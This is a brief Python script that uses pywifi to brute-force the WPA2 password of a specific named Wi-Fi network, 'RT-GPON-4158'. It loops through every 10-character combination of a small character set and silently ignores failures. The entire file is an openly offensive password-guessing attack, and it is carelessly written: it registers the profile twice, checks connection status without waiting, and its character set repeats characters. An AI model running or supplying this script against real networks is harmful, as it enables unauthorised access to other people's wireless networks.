from itertools import product
from pywifi import PyWiFi, const, Profile


def connect_to_wifi(ssid, password):

   wifi = PyWiFi()

   iface = wifi.interfaces()[0]

   profile = Profile()

   profile.ssid = ssid

   profile.auth = const.AUTH_ALG_OPEN

   profile.akm.append(const.AKM_TYPE_WPA2PSK)

   profile.cipher = const.CIPHER_TYPE_CCMP

   profile.key = password

   iface.remove_all_network_profiles()

   iface.add_network_profile(profile)

   iface.connect(iface.add_network_profile(profile))  # Attempt to connect

   # Check connection status

   if iface.status() == const.IFACE_CONNECTED:

       print(f"Successfully connected to {ssid}")

   else:

       print("Failed to connect")



for i in product("WPA8155531", repeat=10):
   try:
      connect_to_wifi("RT-GPON-4158", "".join(i))
   except:
      pass